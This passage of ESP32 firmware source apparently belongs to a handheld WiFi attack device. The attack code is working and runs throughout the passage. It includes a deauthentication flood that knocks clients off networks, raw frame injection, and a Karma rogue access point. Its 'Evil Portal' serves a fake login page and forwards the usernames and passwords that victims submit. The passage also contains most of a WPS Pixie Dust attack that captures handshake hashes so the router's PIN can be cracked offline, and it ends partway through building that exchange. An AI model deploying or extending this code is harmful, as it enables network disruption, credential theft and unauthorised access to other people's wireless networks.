            // Backoff recovery: halve every 10 successful frames
            if (backoffUs > 0 && (txOk % 10) == 0) backoffUs = backoffUs / 2;
        } else {
            txFail++; fpsFail++;
            if (e == ESP_ERR_NO_MEM) {
                // Adaptive backoff: increase until error rate drops below ~10%
                // Start at 500µs, cap at 10ms
                backoffUs = backoffUs == 0 ? 500 : (backoffUs < 10000 ? backoffUs + 500 : 10000);
                esp_rom_delay_us(backoffUs);
            } else if (txFail <= 3 || txFail % 100 == 0) {
                LOG_printf(C_RED "[deauth] err(%d): %s" C_RESET "\n", txFail, esp_err_to_name(e));
            }
        }

        unsigned long now = millis();
        if (now - fpsTs >= 1000) {
            uint32_t total = fpsOk + fpsFail;
            uint32_t errPct = total > 0 ? (fpsFail * 100 / total) : 0;
            float temp = c5_read_temp();
            thermalThrottle(temp);
            LOG_printf(C_CYAN "[deauth] fps=%lu err=%lu%% ok=%d backoff=%luus temp=%.1fC" C_RESET "\n",
                (unsigned long)fpsOk, (unsigned long)errPct, txOk,
                (unsigned long)backoffUs, temp);
            fpsOk = fpsFail = 0;
            fpsTs = now;
        }

        uint8_t inter = k_deauthPerf[s_deauthPerfMode].inter_frame_ms;
        if (inter > 0) {
            vTaskDelay(pdMS_TO_TICKS(inter));
        } else {
            taskYIELD();  // redline: yield without sleeping to let WiFi task drain
        }
    }

    LOG_printf(C_YELLOW "[deauth] stopped ok=%d fail=%d" C_RESET "\n", txOk, txFail);
    deauthTaskHandle = nullptr;
    vTaskDelete(nullptr);
}

static void handleDeauthStart(const uint8_t *p, uint8_t plen) {
    if (plen < 12) { sendNack(C5_ERR_INVALID_FRAME); return; }
    memcpy(deauthBssid,  p,     6);
    memcpy(deauthClient, p + 6, 6);
    deauthReason = plen > 12 ? p[12] : 7;
    uint8_t channel = plen > 13 ? p[13] : 0;

    if (channel > 0) {
        esp_wifi_set_promiscuous(false);  // ensure clean state before band switch
        WiFi.mode(WIFI_STA);
        delay(50);
        if (channel <= 14) esp_wifi_set_band(WIFI_BAND_2G);
        else               esp_wifi_set_band(WIFI_BAND_5G);
        delay(50);
        esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        LOG_printf(C_CYAN "[deauth] band=%s ch=%d\n", channel<=14?"2.4G":"5G", channel);
    }

    if (deauthTaskHandle != nullptr) {
        deauthStop = true;
        unsigned long t = millis();
        while (deauthTaskHandle != nullptr && millis() - t < 400) delay(5);
    }

    deauthStop   = false;
    deauthActive = true;
    if (!taskCreate(deauthTaskFn, "deauth", 4096, nullptr, 5, &deauthTaskHandle)) return;
    taskRegAdd("deauth", &deauthTaskHandle, &deauthStop, RES_PROMISCUOUS | RES_TX_INJECT);
    sendAck();
}

static void handleDeauthStop() {
    deauthStop   = true;
    deauthActive = false;
    unsigned long t = millis();
    while (deauthTaskHandle != nullptr && millis() - t < 600) delay(10);
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    sendAck();
}

// =====================================================================
// Sniffer
// =====================================================================

// Sniff packet queue — callback runs in WiFi task, main loop drains it
// Use pointer queue to avoid copying 244-byte structs on the FreeRTOS queue
#define SNIFF_QUEUE_LEN  24
#define SNIFF_PKT_MAX    244  // 4 meta + 240 frame

struct SniffPkt {
    uint8_t data[SNIFF_PKT_MAX];
    uint16_t len;
};

static QueueHandle_t s_sniffQueue = nullptr;
static volatile uint32_t s_sniffDropped = 0;
static volatile uint32_t s_sniffPktCb   = 0;  // packets received in callback
static uint32_t          s_sniffPktSent = 0;  // packets drained/sent to host
static uint32_t          s_sniffPpsTs   = 0;  // timestamp for PPS window

static void sniffCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!sniffActive) return;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    uint16_t flen = pkt->rx_ctrl.sig_len;
    if (flen > 240) flen = 240;
    if (!s_sniffQueue) return;

    // Allocate from heap — freed in drain loop
    SniffPkt *item = (SniffPkt*)pvPortMalloc(sizeof(SniffPkt));
    if (!item) { s_sniffDropped += 1; return; }

    item->data[0] = pkt->rx_ctrl.channel;
    item->data[1] = (uint8_t)((int8_t)pkt->rx_ctrl.rssi);
    item->data[2] = (flen >> 8) & 0xFF;
    item->data[3] = flen & 0xFF;
    memcpy(item->data + 4, pkt->payload, flen);
    item->len = 4 + flen;

    BaseType_t hp = pdFALSE;
    if (xQueueSendFromISR(s_sniffQueue, &item, &hp) != pdTRUE) {
        vPortFree(item);
        s_sniffDropped += 1;
    } else {
        s_sniffPktCb += 1;
    }
}

static void handleSniffStart(const uint8_t *p, uint8_t plen) {
    uint8_t ch     = plen > 0 ? p[0] : 1;
    uint8_t filter = plen > 1 ? p[1] : 0;

    // Create pointer queue once — stores SniffPkt* (4 bytes/slot, not 246)
    if (!s_sniffQueue) {
        s_sniffQueue = xQueueCreate(SNIFF_QUEUE_LEN, sizeof(SniffPkt*));
        if (!s_sniffQueue) {
            Serial.println("[sniff] queue alloc FAILED");
            sendNack(C5_ERR_INVALID_FRAME);
            return;
        }
    } else {
        // Drain and free stale packets
        SniffPkt *tmp;
        while (xQueueReceive(s_sniffQueue, &tmp, 0) == pdTRUE) vPortFree(tmp);
    }
    s_sniffDropped = 0;
    s_sniffPktCb   = 0;
    s_sniffPktSent = 0;
    s_sniffPpsTs   = millis();

    // WiFi must be in STA mode and initialized before promiscuous
    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    delay(100);

    // Filter: 0=all, 1=mgmt only, 2=data only
    // Use explicit bitmasks (WIFI_PROMIS_FILTER_MASK_ALL may not exist on C5 idf5)
    uint32_t mask;
    if      (filter == 1) mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    else if (filter == 2) mask = WIFI_PROMIS_FILTER_MASK_DATA;
    else                  mask = WIFI_PROMIS_FILTER_MASK_MGMT
                                | WIFI_PROMIS_FILTER_MASK_DATA
                                | WIFI_PROMIS_FILTER_MASK_CTRL
                                | WIFI_PROMIS_FILTER_MASK_MISC;

    wifi_promiscuous_filter_t f = {.filter_mask = mask};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(sniffCb);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

    sniffActive = true;
    LOG_printf(C_CYAN "[sniff] started ch=%d filter=%d\n", ch, filter);
    sendAck();
}

static void handleSniffStop() {
    sniffActive = false;
    esp_wifi_set_promiscuous(false);
    if (s_sniffDropped > 0)
        LOG_printf(C_YELLOW "[sniff] stopped, dropped=%lu\n", (unsigned long)s_sniffDropped);
    sendAck();
}

// Drain sniff queue → send frames to host — call from loop()
static void sniffDrainQueue() {
    if (!sniffActive || !s_sniffQueue) return;

    // Drain up to 16 packets per call — enough to keep up with ~35 pps at 30fps loop
    SniffPkt *item;
    for (int i = 0; i < 16; i++) {
        if (xQueueReceive(s_sniffQueue, &item, 0) != pdTRUE) break;
        sendFrame(C5_RSP_SNIFF_PKT, item->data, item->len);
        vPortFree(item);
        s_sniffPktSent++;
    }

    // PPS log every 1 second — uses LOG_printf which triggers BLE notify (slow),
    // so we snapshot counters here but only log if BLE is not connected OR
    // if it's USB-only (avoid blocking drain with BLE delay).
    uint32_t now = millis();
    if (now - s_sniffPpsTs >= 1000) {
        uint32_t cb   = s_sniffPktCb;
        s_sniffPktCb  = 0;
        uint32_t sent = s_sniffPktSent;
        s_sniffPktSent = 0;
        uint32_t drop  = s_sniffDropped;
        s_sniffDropped = 0;
        s_sniffPpsTs   = now;
        // Use Serial directly to avoid BLE notify delay blocking the drain loop
        Serial.printf(C_CYAN "[sniff] pps_rx=%lu pps_sent=%lu drop=%lu qused=%d" C_RESET "\n",
            (unsigned long)cb, (unsigned long)sent,
            (unsigned long)drop, (int)uxQueueMessagesWaiting(s_sniffQueue));
        // Mirror to BLE non-blocking via queue if connected
        if (bleTerminalConnected()) {
            char buf[80];
            snprintf(buf, sizeof(buf),
                C_CYAN "[sniff] pps_rx=%lu pps_sent=%lu drop=%lu qused=%d" C_RESET "\n",
                (unsigned long)cb, (unsigned long)sent,
                (unsigned long)drop, (int)uxQueueMessagesWaiting(s_sniffQueue));
            bleTerminalLog(buf);
        }
    }
}

// =====================================================================
// Raw inject
// =====================================================================
static void handleInjectPacket(const uint8_t *p, uint8_t plen) {
    if (plen < 3) { sendNack(C5_ERR_INVALID_FRAME); return; }
    uint8_t ch = p[0];
    uint16_t flen = ((uint16_t)p[1] << 8) | p[2];
    if (flen > (uint16_t)(plen - 3)) flen = plen - 3;
    if (ch > 0) esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, p + 3, flen, false);
    (err == ESP_OK) ? sendAck() : sendNack(C5_ERR_INJECT_FAIL);
}

// =====================================================================
// Evil Portal
// =====================================================================
static String _epHtml = "";

static void handleEvilPortalStart(const uint8_t *p, uint8_t plen) {
    if (plen < 1) { sendNack(C5_ERR_INVALID_FRAME); return; }
    uint8_t sl = p[0];
    if (sl > 32) sl = 32;  // fix e: clamp SSID length
    String ssid = String((char*)(p + 1)).substring(0, sl);
    uint16_t hlen = plen > (uint8_t)(sl + 2) ? ((uint16_t)p[1 + sl] << 8) | p[2 + sl] : 0;
    if (hlen > 0 && plen >= sl + 3 + hlen)
        _epHtml = String((char*)(p + 3 + sl)).substring(0, hlen);
    else
        _epHtml = "<html><body><form method=POST>User:<input name=u><br>"
                  "Pass:<input name=p type=password><br><input type=submit value=Login></form></body></html>";
    WiFi.softAP(ssid.c_str());
    if (!dnsServer) dnsServer = new DNSServer();
    dnsServer->start(53, "*", WiFi.softAPIP());
    if (!webServer) webServer = new WebServer(80);
    webServer->on("/", HTTP_GET,  []() { webServer->send(200, "text/html", _epHtml); });
    webServer->on("/", HTTP_POST, []() {
        String u = webServer->arg("u"), pw = webServer->arg("p");
        uint8_t buf[2 + 64 + 64]; uint8_t idx = 0;
        uint8_t ul = u.length() > 64 ? 64 : u.length();
        uint8_t pl = pw.length() > 64 ? 64 : pw.length();
        buf[idx++] = ul; memcpy(buf + idx, u.c_str(), ul); idx += ul;
        buf[idx++] = pl; memcpy(buf + idx, pw.c_str(), pl); idx += pl;
        sendFrame(C5_RSP_EVIL_CRED, buf, idx);
        webServer->send(200, "text/html", "<b>Login successful</b>");
    });
    webServer->onNotFound([]() { webServer->send(200, "text/html", _epHtml); });
    webServer->begin();
    evilActive = true;
    sendAck();
}
static void handleEvilPortalStop() {
    if (webServer) { webServer->stop(); delete webServer; webServer = nullptr; }
    if (dnsServer) { dnsServer->stop(); delete dnsServer; dnsServer = nullptr; }
    WiFi.softAPdisconnect(true);
    evilActive = false;
    sendAck();
}

// =====================================================================
// Karma
// =====================================================================
static void karmaPromiscuousCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!karmaActive || type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    uint8_t *d = pkt->payload;
    if ((d[0] & 0xFC) != 0x40) return; // probe request only
    uint8_t ssid_len = d[25];
    if (ssid_len == 0 || ssid_len > 32) return;
    char ssid[33]; memcpy(ssid, d + 26, ssid_len); ssid[ssid_len] = 0;
    WiFi.softAP(ssid, nullptr, pkt->rx_ctrl.channel);
    uint8_t out[7 + 32];
    memcpy(out, d + 10, 6);
    out[6] = ssid_len;
    memcpy(out + 7, ssid, ssid_len);
    sendFrame(C5_RSP_KARMA_ASSOC, out, 7 + ssid_len);
}
static void handleKarmaStart() {
    wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(karmaPromiscuousCb);
    esp_wifi_set_promiscuous(true);
    karmaActive = true; sendAck();
}
static void handleKarmaStop() {
    karmaActive = false;
    esp_wifi_set_promiscuous(false);
    sendAck();
}

// =====================================================================
// Probe Sniffer
// Passively captures IEEE 802.11 Probe Request frames.
// Extracts: source MAC, target SSID (or wildcard), RSSI, channel.
// Sends async C5_RSP_PROBE_REQ per unique (MAC, SSID) pair seen.
// payload: [mac 6B][rssi 1B (signed)][ch 1B][ssid_len 1B][ssid...]
// =====================================================================
static bool s_probeActive = false;

// Dedup table — avoid flooding with the same probe repeated every 100ms
#define PROBE_DEDUP_MAX 64
#define PROBE_DEDUP_TTL_MS 10000  // re-report same probe after 10s

struct ProbeDedupEntry {
    uint8_t  mac[6];
    char     ssid[33];
    uint32_t lastSeenMs;
};
static ProbeDedupEntry s_probeDedup[PROBE_DEDUP_MAX];
static uint8_t s_probeDedupIdx = 0;

static bool probeIsNew(const uint8_t *mac, const char *ssid) {
    uint32_t now = millis();
    for (int i = 0; i < PROBE_DEDUP_MAX; i++) {
        if (memcmp(s_probeDedup[i].mac, mac, 6) == 0 &&
            strncmp(s_probeDedup[i].ssid, ssid, 32) == 0) {
            if (now - s_probeDedup[i].lastSeenMs < PROBE_DEDUP_TTL_MS) return false;
            s_probeDedup[i].lastSeenMs = now;
            return true;
        }
    }
    // New entry
    uint8_t idx = s_probeDedupIdx % PROBE_DEDUP_MAX;
    memcpy(s_probeDedup[idx].mac, mac, 6);
    strncpy(s_probeDedup[idx].ssid, ssid, 32);
    s_probeDedup[idx].ssid[32] = 0;
    s_probeDedup[idx].lastSeenMs = now;
    s_probeDedupIdx++;
    return true;
}

static void probeCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_probeActive || type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t *d = pkt->payload;
    uint16_t plen    = pkt->rx_ctrl.sig_len;
    if (plen < 26) return;

    // Probe Request: FC=0x40, subtype=0x04 (bits [7:4]=0100)
    if (d[0] != 0x40) return;

    const uint8_t *src = d + 10; // addr2 = source MAC
    if (src[0] & 0x01) return;   // skip multicast

    // Parse SSID IE (ID=0) starting at fixed field offset 24
    char ssid[33] = {0};
    uint8_t ssid_len = 0;
    if (plen >= 26 && d[24] == 0x00) {
        ssid_len = d[25];
        if (ssid_len > 32) ssid_len = 32;
        if (plen >= (uint16_t)(26 + ssid_len))
            memcpy(ssid, d + 26, ssid_len);
    }

    if (!probeIsNew(src, ssid)) return;

    int8_t rssi = (int8_t)pkt->rx_ctrl.rssi;
    uint8_t ch  = pkt->rx_ctrl.channel;

    if (ssid_len == 0)
        LOG_printf(C_YELLOW "[probe] %02X:%02X:%02X:%02X:%02X:%02X  ch%d %ddBm  " C_MAGENTA "<wildcard>" C_RESET "\n",
            src[0],src[1],src[2],src[3],src[4],src[5], ch, rssi);
    else
        LOG_printf(C_YELLOW "[probe] %02X:%02X:%02X:%02X:%02X:%02X  ch%d %ddBm  " C_CYAN "\"%.*s\"" C_RESET "\n",
            src[0],src[1],src[2],src[3],src[4],src[5], ch, rssi, ssid_len, ssid);

    // Send to S3 host
    uint8_t fbuf[6+1+1+1+32]; uint8_t fidx = 0;
    memcpy(fbuf+fidx, src, 6); fidx += 6;
    fbuf[fidx++] = (uint8_t)rssi;
    fbuf[fidx++] = ch;
    fbuf[fidx++] = ssid_len;
    memcpy(fbuf+fidx, ssid, ssid_len); fidx += ssid_len;
    sendFrame(C5_RSP_PROBE_REQ, fbuf, fidx);
}

static void handleProbeSniffStart(const uint8_t *p, uint8_t plen) {
    uint8_t ch = plen > 0 ? p[0] : 0; // 0 = stay on current channel

    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    delay(50);

    memset(s_probeDedup, 0, sizeof(s_probeDedup));
    s_probeDedupIdx = 0;

    wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(probeCb);
    esp_wifi_set_promiscuous(true);

    if (ch > 0) {
        if (ch <= 14) esp_wifi_set_band(WIFI_BAND_2G);
        else          esp_wifi_set_band(WIFI_BAND_5G);
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    }

    s_probeActive = true;
    LOG_printf(C_CYAN "[probe] started ch=%d" C_RESET "\n", ch);
    sendAck();
}

static void handleProbeSniffStop() {
    s_probeActive = false;
    esp_wifi_set_promiscuous(false);
    LOG_printf(C_YELLOW "[probe] stopped" C_RESET "\n");
    sendAck();
}

// =====================================================================
// WPS Pixie Dust Attack
// Active attack: C5 initiates WPS PIN session with target AP,
// captures E-Hash1, E-Hash2, E-SNonce1/2, PKe from M1/M3 messages,
// then S3 brute-forces 11000 PIN candidates offline.
//
// WPS EAP state machine:
//   EAPOL-Start → EAP Identity → WSC_MSG M1 → M2 → M3 → extract
//
// Crypto:
//   DH key exchange (1536-bit WPS prime), HMAC-SHA256, AES-CBC
//   All via mbedTLS (included in ESP-IDF)
//
// Frame injection via patched libnet80211.a
// =====================================================================
#include <mbedtls/sha256.h>
#include <mbedtls/aes.h>
#include <mbedtls/entropy.h>
#include <mbedtls/ctr_drbg.h>
#include <mbedtls/md.h>
#include <mbedtls/bignum.h>

// WPS Diffie-Hellman prime (RFC 3526 1536-bit MODP group 5)
static const uint8_t WPS_DH_PRIME[] = {
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xC9,0x0F,0xDA,0xA2,
    0x21,0x68,0xC2,0x34,0xC4,0xC6,0x62,0x8B,0x80,0xDC,0x1C,0xD1,
    0x29,0x02,0x4E,0x08,0x8A,0x67,0xCC,0x74,0x02,0x0B,0xBE,0xA6,
    0x3B,0x13,0x9B,0x22,0x51,0x4A,0x08,0x79,0x8E,0x34,0x04,0xDD,
    0xEF,0x95,0x19,0xB3,0xCD,0x3A,0x43,0x1B,0x30,0x2B,0x0A,0x6D,
    0xF2,0x5F,0x14,0x37,0x4F,0xE1,0x35,0x6D,0x6D,0x51,0xC2,0x45,
    0xE4,0x85,0xB5,0x76,0x62,0x5E,0x7E,0xC6,0xF4,0x4C,0x42,0xE9,
    0xA6,0x37,0xED,0x6B,0x0B,0xFF,0x5C,0xB6,0xF4,0x06,0xB7,0xED,
    0xEE,0x38,0x6B,0xFB,0x5A,0x89,0x9F,0xA5,0xAE,0x9F,0x24,0x11,
    0x7C,0x4B,0x1F,0xE6,0x49,0x28,0x66,0x51,0xEC,0xE4,0x5B,0x3D,
    0xC2,0x00,0x7C,0xB8,0xA1,0x63,0xBF,0x05,0x98,0xDA,0x48,0x36,
    0x1C,0x55,0xD3,0x9A,0x69,0x16,0x3F,0xA8,0xFD,0x24,0xCF,0x5F,
    0x83,0x65,0x5D,0x23,0xDC,0xA3,0xAD,0x96,0x1C,0x62,0xF3,0x56,
    0x20,0x85,0x52,0xBB,0x9E,0xD5,0x29,0x07,0x70,0x96,0x96,0x6D,
    0x67,0x0C,0x35,0x4E,0x4A,0xBC,0x98,0x04,0xF1,0x74,0x6C,0x08,
    0xCA,0x23,0x73,0x27,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,0xFF
};
static const uint8_t WPS_DH_GEN[] = { 0x02 };

// WPS attribute types
#define WPS_ATTR_VERSION         0x104A
#define WPS_ATTR_MSG_TYPE        0x1022
#define WPS_ATTR_UUID_E          0x1047
#define WPS_ATTR_UUID_R          0x1048
#define WPS_ATTR_AUTH_TYPE_FLAGS 0x1004
#define WPS_ATTR_ENCR_TYPE_FLAGS 0x100D
#define WPS_ATTR_CONN_TYPE_FLAGS 0x100B
#define WPS_ATTR_CONFIG_METHODS  0x1008
#define WPS_ATTR_WPS_STATE       0x1044
#define WPS_ATTR_MANUFACTURER    0x1021
#define WPS_ATTR_MODEL_NAME      0x1023
#define WPS_ATTR_MODEL_NUMBER    0x1024
#define WPS_ATTR_SERIAL_NUMBER   0x1042
#define WPS_ATTR_PRIMARY_DEV_TYPE 0x1054
#define WPS_ATTR_DEV_NAME        0x1011
#define WPS_ATTR_RF_BANDS        0x103C
#define WPS_ATTR_ASSOC_STATE     0x1002
#define WPS_ATTR_DEV_PASS_ID     0x1012
#define WPS_ATTR_CONFIG_ERROR    0x1009
#define WPS_ATTR_OS_VERSION      0x102D
#define WPS_ATTR_PUBLIC_KEY      0x1032
#define WPS_ATTR_AUTH_TYPE       0x1005
#define WPS_ATTR_ENCR_TYPE       0x100F
#define WPS_ATTR_E_HASH1         0x1014
#define WPS_ATTR_E_HASH2         0x1015
#define WPS_ATTR_E_SNONCE1       0x1016
#define WPS_ATTR_E_SNONCE2       0x1017
#define WPS_ATTR_ENCRYPTED_SETTINGS 0x1018
#define WPS_ATTR_AUTHENTICATOR   0x1005

// WPS message types
#define WPS_MSG_M1 0x04
#define WPS_MSG_M2 0x05
#define WPS_MSG_M3 0x07
#define WPS_MSG_M4 0x08
#define WPS_MSG_NACK 0x0E

struct WpsPixieData {
    uint8_t  apMac[6];
    uint8_t  ourMac[6];
    uint8_t  apChannel;

    // DH keys — stored as raw 192-byte big-endian values
    uint8_t  PKr[192];   // our public key: g^x mod p
    uint8_t  PKe[192];   // AP's public key from M1
    uint8_t  privKey[192]; // our private key x
    uint8_t  authKey[32];
    uint8_t  keyWrapKey[16];
    uint8_t  emsk[32];

    // From M1
    uint8_t  eNonce[16]; // Enrollee nonce
    uint8_t  rNonce[16]; // Registrar nonce (ours, random)

    // From M3 (Pixie Dust targets)
    uint8_t  eHash1[32];
    uint8_t  eHash2[32];

    // From M4 encrypted settings (need KeyWrapKey to decrypt)
    uint8_t  eSNonce1[16];
    uint8_t  eSNonce2[16];

    bool gotM1, gotM3, gotM4;
    uint8_t  eapId;
    uint16_t msgLen;

    mbedtls_mpi X;    // our private key
    mbedtls_mpi GX;   // our public key = g^X mod p
    mbedtls_ctr_drbg_context drbg;
    mbedtls_entropy_context  entropy;
};

static WpsPixieData *s_wps = nullptr;
static bool          s_wpsActive = false;
static bool          s_wpsStop   = false;
static TaskHandle_t  s_wpsTask   = nullptr;

// WPS attribute builder helpers
static uint8_t* wps_put_attr(uint8_t *p, uint16_t type, const uint8_t *val, uint16_t len) {
    *p++ = (type >> 8) & 0xFF;
    *p++ = type & 0xFF;
    *p++ = (len >> 8) & 0xFF;
    *p++ = len & 0xFF;
    memcpy(p, val, len); p += len;
    return p;
}

static uint8_t* wps_put_u8(uint8_t *p, uint16_t type, uint8_t v) {
    return wps_put_attr(p, type, &v, 1);
}
static uint8_t* wps_put_u16(uint8_t *p, uint16_t type, uint16_t v) {
    uint8_t b[2] = {(uint8_t)(v>>8), (uint8_t)v};
    return wps_put_attr(p, type, b, 2);
}

// Find WPS attribute in payload, return pointer to value or NULL
static const uint8_t* wps_find_attr(const uint8_t *data, uint16_t dlen, uint16_t type, uint16_t *out_len) {
    uint16_t off = 0;
    while (off + 4 <= dlen) {
        uint16_t t = ((uint16_t)data[off] << 8) | data[off+1];
        uint16_t l = ((uint16_t)data[off+2] << 8) | data[off+3];
        off += 4;
        if (t == type) {
            if (out_len) *out_len = l;
            return data + off;
        }
        off += l;
    }
    return nullptr;
}

// HMAC-SHA256
static void hmac_sha256(const uint8_t *key, uint16_t klen,
                        const uint8_t *data, uint16_t dlen,
                        uint8_t *out) {
    mbedtls_md_context_t ctx;
    mbedtls_md_init(&ctx);
    mbedtls_md_setup(&ctx, mbedtls_md_info_from_type(MBEDTLS_MD_SHA256), 1);
    mbedtls_md_hmac_starts(&ctx, key, klen);
    mbedtls_md_hmac_update(&ctx, data, dlen);
    mbedtls_md_hmac_finish(&ctx, out);
    mbedtls_md_free(&ctx);
}

// KDF for WPS: HMAC-SHA256 based key derivation
static void wps_kdf(const uint8_t *key, uint16_t klen,
                    const uint8_t *personalization, uint16_t plen,
                    uint8_t *out, uint16_t outlen) {
    uint8_t iter[4];
    uint8_t tmp[32];
    uint16_t off = 0;
    for (uint32_t i = 1; off < outlen; i++) {
        iter[0]=(i>>24)&0xFF; iter[1]=(i>>16)&0xFF; iter[2]=(i>>8)&0xFF; iter[3]=i&0xFF;
        // HMAC-SHA256(key, iter || personalization || outlen_bits_BE)
        uint8_t msg[4 + 128 + 4];
        uint16_t ml = 0;
        memcpy(msg+ml, iter, 4); ml+=4;
        uint16_t cp = plen < 128 ? plen : 128;
        memcpy(msg+ml, personalization, cp); ml+=cp;
        uint32_t bits = outlen * 8;
        msg[ml++]=(bits>>24)&0xFF; msg[ml++]=(bits>>16)&0xFF;
        msg[ml++]=(bits>>8)&0xFF;  msg[ml++]=bits&0xFF;
        hmac_sha256(key, klen, msg, ml, tmp);
        uint16_t copy = (outlen - off < 32) ? (outlen - off) : 32;
        memcpy(out + off, tmp, copy);
        off += copy;
    }
}

// Derive AuthKey, KeyWrapKey, EMSK from DH shared secret
static void wps_derive_keys(WpsPixieData *w, const uint8_t *dhSecret, uint16_t dhSecLen) {
    uint8_t dhHash[32];
    mbedtls_sha256(dhSecret, dhSecLen, dhHash, 0);

    uint8_t kdfInput[38];
    memcpy(kdfInput,    w->eNonce, 16);
    memcpy(kdfInput+16, w->apMac,  6);
    memcpy(kdfInput+22, w->rNonce, 16);

    uint8_t kdk[32];
    hmac_sha256(dhHash, 32, kdfInput, 38, kdk);

    uint8_t keys[80];
    static const uint8_t personalization[] = "Wi-Fi Easy and Secure Key Derivation";
    wps_kdf(kdk, 32, personalization, sizeof(personalization)-1, keys, 80);

    memcpy(w->authKey,    keys,    32);
    memcpy(w->keyWrapKey, keys+32, 16);
    memcpy(w->emsk,       keys+48, 32);
}

// DH: compute g^x mod p using mbedtls_mpi, store result in out[192]
static void wps_dh_compute(const uint8_t *base192, // g or PKe
                            const mbedtls_mpi *exp,  // our private key
                            uint8_t *out192) {
    mbedtls_mpi B, P, R;
    mbedtls_mpi_init(&B); mbedtls_mpi_init(&P); mbedtls_mpi_init(&R);
    mbedtls_mpi_read_binary(&B, base192, 192);
    mbedtls_mpi_read_binary(&P, WPS_DH_PRIME, sizeof(WPS_DH_PRIME));
    mbedtls_mpi_exp_mod(&R, &B, exp, &P, nullptr);
    mbedtls_mpi_write_binary(&R, out192, 192);
    mbedtls_mpi_free(&B); mbedtls_mpi_free(&P); mbedtls_mpi_free(&R);
}

// Build 802.11 Data frame with EAPOL payload
static uint16_t buildEapolFrame(uint8_t *out,
                                 const uint8_t *src, const uint8_t *dst,
                                 const uint8_t *eapol, uint16_t eapol_len) {
    uint8_t *p = out;
    // 802.11 Data + ToDS
    *p++=0x08; *p++=0x01;
    *p++=0x3A; *p++=0x01;
    // addr1=BSSID(dst), addr2=src, addr3=dst
    memcpy(p,dst,6); p+=6;
    memcpy(p,src,6); p+=6;
    memcpy(p,dst,6); p+=6;
    *p++=0x00; *p++=0x00; // seq
    // LLC/SNAP for 0x888E
    *p++=0xAA; *p++=0xAA; *p++=0x03;
    *p++=0x00; *p++=0x00; *p++=0x00;
    *p++=0x88; *p++=0x8E;
    memcpy(p, eapol, eapol_len); p += eapol_len;
    return (uint16_t)(p - out);
}

// Send EAPOL-Start
static void wps_send_eapol_start(WpsPixieData *w) {
    uint8_t eapol[4] = {0x01, 0x01, 0x00, 0x00}; // version=1, type=EAPOL-Start, len=0
    uint8_t frame[200];
    uint16_t flen = buildEapolFrame(frame, w->ourMac, w->apMac, eapol, 4);
    esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
    LOG_printf(C_CYAN "[wps] sent EAPOL-Start" C_RESET "\n");
}

// Send EAP Response Identity
static void wps_send_eap_identity(WpsPixieData *w) {
    static const char identity[] = "WFA-SimpleConfig-Enrollee-1-0";
    uint8_t eap[5 + sizeof(identity)];
    eap[0] = 0x02; // Response
    eap[1] = w->eapId;
    uint16_t elen = 5 + (uint16_t)(sizeof(identity)-1);
    eap[2] = (elen>>8)&0xFF; eap[3] = elen&0xFF;
    eap[4] = 0x01; // Identity
    memcpy(eap+5, identity, sizeof(identity)-1);

    uint8_t pkt[6+elen];
    pkt[0]=0x01; pkt[1]=0x00; pkt[2]=(elen>>8)&0xFF; pkt[3]=elen&0xFF;
    memcpy(pkt+4, eap, elen);
    uint8_t frame[300];
    uint16_t flen = buildEapolFrame(frame, w->ourMac, w->apMac, pkt, 4+elen);
    esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
    LOG_printf(C_CYAN "[wps] sent EAP Identity" C_RESET "\n");
}

// Build WSC_MSG M2 (our response to M1)
static uint16_t wps_build_m2(WpsPixieData *w, uint8_t *out, uint16_t maxlen) {
    uint8_t *p = out;
    uint8_t v = 0x10; // Version 1.0
    p = wps_put_u8(p, WPS_ATTR_VERSION, v);
    p = wps_put_u8(p, WPS_ATTR_MSG_TYPE, WPS_MSG_M2);

    // Enrollee Nonce (echo back from M1)
    p = wps_put_attr(p, 0x101A, w->eNonce, 16); // Enrollee Nonce

    // Registrar Nonce (random)
    p = wps_put_attr(p, 0x1039, w->rNonce, 16); // Registrar Nonce

    // UUID-R (random)
    uint8_t uuid[16]; mbedtls_ctr_drbg_random(&w->drbg, uuid, 16);
    p = wps_put_attr(p, WPS_ATTR_UUID_R, uuid, 16);

    // Public Key (our DH public key)
    p = wps_put_attr(p, WPS_ATTR_PUBLIC_KEY, w->PKr, 192);

    // Auth Type Flags: WPA2-Personal
    p = wps_put_u16(p, WPS_ATTR_AUTH_TYPE_FLAGS, 0x0022);
    // Encr Type Flags: AES
    p = wps_put_u16(p, WPS_ATTR_ENCR_TYPE_FLAGS, 0x0008);
    // Config Methods: PBC + PIN
    p = wps_put_u16(p, WPS_ATTR_CONFIG_METHODS, 0x0188);
    // Manufacturer
    static const char mfr[] = "WFA";
    p = wps_put_attr(p, WPS_ATTR_MANUFACTURER, (const uint8_t*)mfr, 3);
    // Model
    static const char model[] = "Virtual";
